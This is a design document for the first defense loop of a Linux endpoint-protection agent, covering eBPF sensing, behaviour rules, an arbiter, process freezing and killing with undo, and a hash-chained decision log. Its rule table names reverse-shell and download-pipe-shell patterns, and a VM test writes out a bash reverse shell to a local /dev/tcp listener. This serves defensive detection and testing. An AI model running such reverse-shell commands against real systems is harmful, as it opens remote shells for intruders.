# Phase 1A — First defense loop (design)

- Date: 2026-12-07
- Status: draft, awaiting owner approval
- Parent design: `DESIGN.md` (authoritative). This document reorders the roadmap (§22) and scopes the first sub-project of the new phase 1.

## 1. Intent

Vigil exists to **defend**, not to display. The roadmap as written makes phase 1 detection-only and lets Vigil act for the first time in phase 2, about ten weeks later. The owner rejected that framing: every phase must move towards real, autonomous defense.

Phase 1A therefore builds the thinnest **end-to-end defense loop** that can stop a real attack on its own, using pieces that later phases widen instead of replace:

```
kernel events → sensor → core (process tree, rules) → arbiter → responder → kernel/cgroups
                                        └──────────────→ decision log (+ undo references)
```

Success: inside the test VM, a web server that spawns a reverse shell has that shell frozen and killed automatically in under one second, with a hash-chained decision log entry that explains why, and every reversible action can be undone with one command. On a test machine the same loop runs as a boot-time service in **shadow mode** and its false alarms are measured.

## 2. Goals

1. Three long-running processes, as in DESIGN §6.1: `vigil-sensor` (`CAP_BPF` + `CAP_PERFMON`), `vigil-core` (no capabilities), `vigil-responder` (root, tiny). They talk over UNIX sockets.
2. Process lifecycle in the kernel: fork, exec (with arguments) and exit events. A process tree in core keyed by `(pid, start_time)`.
3. A small rule engine with eight high-precision behaviour rules (§6), written as internal modules against the module trait (DESIGN §14.2).
4. The arbiter (DESIGN §5.5, §12.4) as its own crate: catalogue, entity check, protected assets, authority ceiling, shadow mode, rate and blast-radius limits. Property-tested.
5. The responder with four actions and their undo: `freeze_process`, `kill_process_tree`, `deny_exec`, `deny_bind`, plus `notify` (log only).
6. Decision log: JSON Lines, schema `vigil.decision/1`, hash chain, English and Turkish template summaries.
7. `vigil` CLI: `status`, `events`, `cases`, `decisions`, `undo`, `mode`, `panic-off`.
8. A systemd unit set in `vigil.slice` (`MemoryMax=1G`, `CPUQuota`) and an install script. Boot switch `vigil.disable=1` keeps working.
9. Attack-simulation tests in the VM that prove the loop end to end, and recovery tests (panic-off, agent crash, boot disable).

## 3. Non-goals (later sub-projects)

- Port table, `sock_diag`, portless listeners, nftables (`block_ip`, `block_port`): **1B — ports**, next.
- Full rule DSL, Sigma import, the 30 baseline rules: **1C — rules**.
- Critical-event ring buffer, in-kernel rate limits, secret redaction, disk budget and reserved space, output sanitisation beyond §8.4: **1D — hardening**.
- DNS, SNI, JA4: **1E — network T1**.
- Strong operator authentication (§17.1), self-protection hooks, encrypted undo store, quarantine, TUI, own models: later phases as in DESIGN §22.
- `vigil-execgate` is not deployed in 1A (no hash feed exists yet); it returns with the file sensor in phase 3.
- A persistent queryable event store (SQLite). Phase 1A keeps recent events in bounded memory and keeps the existing zstd recorder for history (§7.3).

## 4. Anti-goals

- A false positive that freezes or kills the owner's own work (terminal, editor, browser, desktop session, build tools). This is worse than a missed detection in this phase; rules are chosen for precision, not coverage.
- Any action that cannot be explained by the decision log entry that caused it.
- Any enforcement that survives the death of Vigil's processes (denies detach on loader exit; frozen processes are thawed by `panic-off` and on responder start-up, see §8.3).
- Acting on a test machine before the owner explicitly switches it from shadow to enforce.

## 5. Constraints (from the project)

- Rust user space, C + CO-RE eBPF loaded by Aya (ADR 0001). Static musl binaries; **no crates with C parts** (no musl C toolchain on the build host). This rules out bundled SQLite and `libnftnl` bindings for now.
- eBPF programs and maps are never pinned.
- Enforcement is tested in the VM (`vm/run-tests.sh`) before it runs on the host; the host starts in shadow mode.
- TDD; English code and docs; `ARASTIRMA.md` checked when `DESIGN.md` changes.
- Kernel support floor stays as in phase 0 (verified on 6.1, 6.12, 7.3).

## 6. Approaches considered

| Approach | Trade-off | Decision |
|---|---|---|
| A. Roadmap as written: finish all 13 detection-only items, then phase 2 | Broad visibility first; no defense for ~10 weeks; builds detection features without knowing what the response path needs | Rejected: contradicts the owner's intent |
| **B. Vertical defense slice first** (this document), then widen in 1B–1E | Defends from the first sub-project; forces the IPC, arbiter and undo interfaces to exist early so later work plugs in; coverage starts small | **Chosen** (Claude's call, owner delegated the how) |
| C. Ports first: port table + automatic port closing as the first defense | Port protection is wanted; but it needs nftables, which has no pure-Rust path yet, and it does not exercise process containment | Becomes 1B, directly after 1A |

## 7. Design

### 7.1 Processes and IPC

| Process | User | Socket | Talks to |
|---|---|---|---|
| `vigil-sensor` | `vigil` + `CAP_BPF`, `CAP_PERFMON` | `/run/vigil/sensor.sock` | streams events to core; accepts `deny_exec`/`deny_bind`/`allow_*` commands from the responder only |
| `vigil-core` | `vigil`, no capabilities | `/run/vigil/core.sock` | receives events; sends approved commands to the responder; serves the CLI |
| `vigil-responder` | root | `/run/vigil/responder.sock` | accepts typed commands from core only; executes; returns undo records |

- Peers are authenticated with `SO_PEERCRED` (expected uid of the peer process; the CLI's security-lowering commands require uid 0 in 1A as an interim measure until §17.1 exists).
- Wire format: newline-delimited JSON of versioned message enums defined in `vigil-proto` (`vigil.ipc/1`). Debuggable, and the measured event rate on the host (~30 events/s at idle) makes its cost irrelevant. Switching to a binary encoding later only touches `vigil-proto`.
- The sensor keeps streaming when core is not connected (drops are counted and reported on reconnect). Core reconnects with back-off.

### 7.2 Sensor additions (kernel side)

- `sched_process_fork`, `sched_process_exit` tracepoints → `fork` and `exit` events with parent/child `(pid, start_time)`.
- `exec` events gain the argument vector: read from the new `mm->arg_start..arg_end` in `sched_process_exec` (bounded to 1 KiB, truncation flagged), and the executable's file key from `bprm->file` (already present). The deny decision stays in `bprm_check_security`.
- **Executable identity, not the caller's path.** `bprm->filename` is whatever the caller passed (`./x`, `/dev/fd/3`), so rules never use it. The sensor resolves the absolute path of `bprm->file` in the kernel with a bounded dentry walk (`d_parent` up to 32 components, crossing mounts via `struct mount`), which works on every supported kernel (`bpf_d_path` needs sleepable LSM, the `bpf_path_d_path` kfunc needs ≥ 6.12). Paths longer than the bound are flagged `truncated` and treated as unknown location.
- `exec` events gain file flags read from the inode: `unlinked` (`i_nlink == 0`) and `memfd` (dentry name starts with `memfd:` on the shmem mount). Fileless rules use these flags, never the filename.
- Scripts: `bprm_check_security` runs once for the script and once for the interpreter. The event keeps both: `file` = the script, `interpreter` = the interpreter's key and path. `sched_process_exec` joins argv to the pending `bprm` record of the same task.
- `exec` events gain the parent's `(pid, start_time)`.
- Event schema bumps to `vigil.event/2` (fork, exit, argv, parent). The Python schema and converter follow.
- On start-up the sensor emits a snapshot of existing processes as `snapshot` events, so core's tree is complete (servers started before Vigil are the main scenario). It uses a **BPF task iterator** (`iter/task`, kernel ≥ 5.8), not `/proc`: reading `/proc/<pid>/exe` of other users' processes needs `CAP_SYS_PTRACE`, which the sensor does not have (ADR 0002 stays unchanged), and `/proc` start times are in clock ticks while BPF keys use `start_boottime` in ns. The iterator reads pid, `start_boottime`, parent, exe file key and path (same dentry walk), uid and cgroup id; argv comes from `mm->arg_start` with the same bound. The first plan task is a spike proving this on 6.1, 6.12 and 7.3.

### 7.3 Core

- **Process tree:** map `(pid, start_time) → Process {ppid key, exe path, exe file key, argv, uid, cgroup, first_seen}`; exited processes are kept for a bounded grace period (default 60 s, cap 10 000) so rules and cases can still reference them.
- **Recent events:** bounded ring in memory (default 50 000 events). The recorder from phase 0 moves into core as an optional sink.
- **Module trait** (DESIGN §14.2), internal modules only in 1A:

  ```rust
  trait Module {
      fn manifest(&self) -> &Manifest;           // name, version, mode, proposes, max_level
      fn on_event(&mut self, ev: &Event, ctx: &Ctx) -> Vec<Finding>;  // findings carry proposals
  }
  ```

  `Ctx` gives read-only access to the process tree and the clock. Modules never execute actions.
- **Rules (internal module `behaviour`)** for 1A. Identity is by executable path and file key from the kernel, never `comm`/`argv[0]`:

  | Rule id | Matches | Severity | Proposed actions |
  |---|---|---|---|
  | `server_spawns_shell` | a shell whose ancestor chain within 3 hops contains a server executable. Servers come in two tiers (lists per profile in `rules.toml`). **Tier 1, never spawns shells:** nginx, caddy, lighttpd, redis-server, mysqld/mariadbd, mongod. **Tier 2, may spawn shells as normal work:** php-fpm, apache2/httpd (CGI), postgres (`archive_command`), java, node | tier 1: critical; tier 2: only as a second signal (raises any other rule's finding in the same tree to critical), alone it is `notify` | tier 1: freeze, kill tree |
  | `reverse_shell_args` | argv of a shell or interpreter matching reverse-shell forms (`/dev/tcp/`, `/dev/udp/`, `nc`/`ncat` with `-e`/`-c`, `socat` with `exec:`/`system:`, `bash -i` with redirect to a socket, interpreter one-liners that `connect` and `dup2`/`pty.spawn`) | critical | freeze, kill tree |
  | `exec_from_tmp_by_service` | exec of a file whose kernel-resolved path is under `/tmp`, `/var/tmp`, `/dev/shm`, by a process whose ancestor is a server (either tier) or that runs in a system service cgroup | high | freeze, deny_exec of that file |
  | `memfd_exec` | exec of a file with the `memfd` flag. Exempt: the executing process's own exe file key equals a known container runtime binary (`runc`, `crun`, resolved from the kernel at start-up), because runtimes re-exec themselves from a memfd (CVE-2019-5736 mitigation). An attacker able to run the runtime binary as root already has root | critical | freeze, kill tree |
  | `download_pipe_shell` | shell argv containing `curl`/`wget`/`fetch` piped into `sh`/`bash`, when the shell's ancestor is a server or service cgroup | high | freeze |
  | `deleted_binary_exec` | exec of a file with the `unlinked` flag (only possible through an fd), outside package-manager processes and the runtime exemption above | high | freeze |
  | `shell_connects_out` | a shell process (not a child of a terminal emulator or `sshd` session) makes an outbound `connect` to a public address | high | freeze |
  | `listener_from_tmp` | `bind` by an executable whose kernel-resolved path is under `/tmp`, `/var/tmp`, `/dev/shm`. Server profile also: home directories, non-loopback binds only. Desktop profile never matches home directories (development servers under `target/`, IDE helpers, AppImages) | high | deny_bind of that port, freeze |

  A "shell" is identified by the executable's path and file key (`/bin/sh`, `bash`, `dash`, `zsh`, `ash`, `fish`). For multi-call binaries (`busybox`), `argv[0]` selects the applet and therefore the behaviour, so it is used there: an attacker who changes it gets a different applet, not a hidden shell.

  Rules are Rust code in 1A, with their thresholds and lists in TOML (`/etc/vigil/rules.toml`). The DSL replaces the code in 1C; the rule ids stay.
- **Cases:** findings about the same process tree within 60 s join one case. A case has an id, the involved entities (process keys, files, ports, addresses), findings and decisions.

### 7.4 Arbiter (`vigil-arbiter` crate)

Deterministic, no I/O, fully unit- and property-tested. For each proposal, in order (DESIGN §5.5):

1. Action in the catalogue, and the proposing module declared it in `proposes`.
2. Target exists in the case's entities (process key still alive, file key known, port in the event).
3. Target not protected. Built-in: PID 1, all `vigil-*` processes, the session manager and display server of active sessions (from `/run/systemd/sessions` or the process tree of `loginctl` sessions), `sshd` listener, `systemd-*` daemons, the processes of the CLI user's controlling terminal. User additions in `/etc/vigil/protected.toml`.
4. Effective level `min(profile ceiling, rule ceiling, module max_level)` allows the action (`freeze`, `deny_*` need `contain`; `kill_process_tree` needs `remediate`).
5. Mode: in `shadow`, every approval is recorded as `would_act` and nothing is sent to the responder. Reflex exceptions (DESIGN §12.6) are not active in 1A: shadow means no action at all.
6. Rate limits: per action type per minute (default 10), per case (default 5 actions); exceeding them switches the case to `approval_required` and logs it.

Output: `Decision {approved, rejected (with check name), mode}` written to the decision log before any command is sent. `approval_required` means "logged, not executed" in 1A; an approval command arrives with strong authentication in phase 2.

### 7.5 Responder

- Accepts only typed commands from core; each carries the decision log sequence number.
- **Quarantine cgroup placement.** On systemd hosts, quarantine lives in the responder unit's delegated subtree: `vigil-responder.service` has `Delegate=yes`, `KillMode=process` (stopping or restarting the responder must not kill quarantined processes), `ProtectControlGroups=no`; the responder moves itself into the leaf `<unit>/responder/` and creates `<unit>/quarantine/<case>/` (cgroup v2 no-internal-processes rule). `ExecStopPost=vigil-responder --thaw-all` thaws everything when the unit stops, so stopping Vigil never leaves processes frozen. Without systemd: a top-level `/sys/fs/cgroup/vigil/` with the same layout. cgroup v1-only hosts are unsupported for freeze in 1A (reported at start-up).
- `freeze_process`: record each process's original cgroup, move the tree, set `cgroup.freeze=1`, rescan for children created during the move and repeat until stable (bounded rounds). Undo: move back to recorded cgroups, thaw.
- **PID reuse.** A pidfd keeps `struct pid` alive, not the PID number. For each target: open a pidfd and check the start time; write the PID to `cgroup.procs`; then `pidfd_send_signal(pidfd, 0)`. If the process is still alive, the number was never reused and the move hit the right process. If it died in between, read the start time of whatever now holds that PID and move it back if it is not ours.
- `kill_process_tree`: freeze first, then `cgroup.kill`. Irreversible; the undo record states so; executable path and file key are kept in the case.
- `deny_exec` / `deny_bind`: forwarded to the sensor; undo removes the entry. Entries are lost when the sensor restarts, so the responder, which owns the undo records, re-applies every active deny after it reconnects to the sensor.
- Undo records are JSON files in `/var/lib/vigil/undo/` (0600, root). `vigil undo <action-id>` and `vigil undo --case <id>`.
- On start-up the responder thaws and returns any processes left in `vigil.quarantine` by a previous crash unless the case is still active in core (a crash must not leave the system frozen).

### 7.6 Decision log

- `/var/lib/vigil/decisions/decisions-<n>.jsonl`, 0600, owner `vigil`. Schema `vigil.decision/1` as in DESIGN §11.2 minus model signals.
- Each record holds `prev_hash` (SHA-256 of the previous record's bytes). `vigil decisions verify` checks the chain. Off-host anchoring comes with the heartbeat in phase 2.
- `summary.en` / `summary.tr` from templates per rule id and action.
- Untrusted strings (argv, paths) are stored as data; the CLI escapes control characters when printing.
- Privacy in 1A: argv is stored unredacted (secret redaction is 1D), so the decision log, undo records and core's socket are readable by root only, and every `vigil` command requires uid 0 (run with `sudo`). A read-only group for status bars comes with 1D.

### 7.7 Modes and profiles (minimal)

- `/etc/vigil/vigil.toml`: `mode = "shadow" | "enforce"`, `ceiling = "observe" | "notify" | "contain" | "remediate" | "full"`, `profile = "desktop" | "server"` (selects the server list and defaults).
- Defaults: `mode = "shadow"`, `ceiling = "remediate"`, profile chosen at install.
- `vigil mode enforce|shadow` (uid 0). `vigil panic-off` (uid 0): undo every reversible action, switch to `shadow`.

### 7.8 CLI

`vigil status` (processes up, mode, events/s, drops, memory/CPU of each process, open cases), `vigil events [--follow]`, `vigil cases`, `vigil case <id>`, `vigil decisions [--follow] [verify]`, `vigil undo`, `vigil mode`, `vigil panic-off`. Human-readable by default, `--json` for scripts.

### 7.9 Packaging

- `packaging/systemd/`: `vigil.slice` (`MemoryMax=1G`, `MemoryHigh=900M`, `CPUQuota=` per DESIGN §6.3), `vigil-sensor.service`, `vigil-core.service`, `vigil-responder.service` with `AmbientCapabilities`, `ProtectSystem`, `NoNewPrivileges` where possible, and `ConditionKernelCommandLine=!vigil.disable=1`.
- `packaging/install.sh`: creates user `vigil`, installs binaries to `/usr/local/bin`, config to `/etc/vigil`, units; asks desktop or server; starts in shadow. `packaging/uninstall.sh` reverses it. Other init systems come later (DESIGN §19).

## 8. Testing

### 8.1 Unit and property tests (host, `cargo test`)
Process tree (fork/exec/exit ordering, PID reuse with different start time), each rule (positive and negative fixtures, including look-alike `comm`), arbiter (property: no approval targets a protected entity, none exceeds the ceiling, shadow never emits commands, rate limits hold), decision log chain (tamper detection), IPC encoding round trips.

### 8.2 VM tests (`tests/vm/`)
- `60-loop-reverse-shell`: a fake `nginx` (a copy of a small server binary installed as `/usr/sbin/nginx` under a service cgroup) spawns `bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'` against a local listener; expect the shell frozen then killed within 1 s, the listener sees the connection closed, a decision record with `server_spawns_shell` and `reverse_shell_args`.
- `61-loop-shadow`: same scenario in shadow mode: nothing frozen, decision records say `would_act`.
- `62-loop-undo`: `exec_from_tmp_by_service` → freeze + deny_exec; `vigil undo --case` thaws and allows exec again.
- `63-loop-protected`: a rule match on a protected process (e.g. shell under `sshd` session) is rejected with `not_protected`.
- `64-recovery`: `panic-off` restores everything; killing the responder while a process is frozen, then restarting it, thaws the process; `vigil.disable=1` starts nothing.
- `65-false-positive-desktop`: a desktop-like workload (terminal shell, `git`, `cargo build`, `npm run` with shell children, `curl` to public hosts) produces **no** findings.

### 8.3 On a real host
Install in shadow mode; one week of normal use; report findings per day, RAM and CPU of each process. Switching the host to enforce is a separate owner decision.

## 9. Exit criteria

1. VM tests 60–65 pass on Debian 12 and 13.
2. On the host in shadow mode for 7 days: false findings counted and each one explained; combined RSS < 200 MB; CPU < 2 % average.
3. Decision log chain verifies; every reversible action in the VM tests was undone by `vigil undo` or `panic-off`.

## 10. Roadmap change (applied to DESIGN.md §22 on approval)

- Phase 1 becomes "First defense loop and coverage", split into 1A (this document), 1B ports, 1C rules, 1D hardening, 1E network T1.
- Items moved from phase 2 into 1A: minimal arbiter, `freeze`/`kill`/`deny_*` with undo, `panic-off`, shadow mode, recovery tests for these actions.
- Phase 2 keeps: full action catalogue, nftables (unless 1B already did it), profiles with automatic switching, install-time compromise assessment, strong authentication, self-protection, encrypted undo store and quarantine.

## 11. Builder check resolutions

A fresh reviewer read this design. Its points and the calls made:

1. Fileless detection used `bprm->filename`, which is `/dev/fd/N` for `fexecve`: now inode flags (`unlinked`, `memfd`) from the kernel; container runtimes exempted by exe file key.
2. `listener_from_tmp` would hit development servers in home directories: home dropped on desktop, non-loopback only on servers.
3. A `/proc` snapshot needs `CAP_SYS_PTRACE` and uses different time units: BPF task iterator instead; capabilities unchanged; spike first.
4. Quarantine cgroup outside systemd's delegation, unit kill semantics: delegated subtree, `KillMode=process`, thaw on stop.
5. `bprm->filename` can be relative: kernel-side path resolution of `bprm->file`; scripts keep script and interpreter.
6. php-fpm, postgres, java spawn shells as normal work: two server tiers.
7. Unredacted argv: root-only access in 1A, redaction in 1D.
8. Wrong `/dev/tcp` syntax in the VM test: fixed.
9. `approval_required` had no approval path: means logged-not-executed until phase 2.
10. pidfd does not reserve the PID number: post-move liveness check and correction.
11. Phase 0 Task 10 prerequisite: already complete (2026-12-07).
12. `vigil-execgate` in 1A: not deployed.

## 12. Left to the builder

- Crate split inside the workspace (`vigil-core`, `vigil-arbiter`, `vigil-responder`, `vigil-cli` per DESIGN §21) and module boundaries within them.
- Exact IPC message names, buffer sizes and back-off timings.
- The concrete server-binary list per distribution (paths differ), as long as identity uses the kernel's exe path/file key.
- How the fake server in the VM test is built.
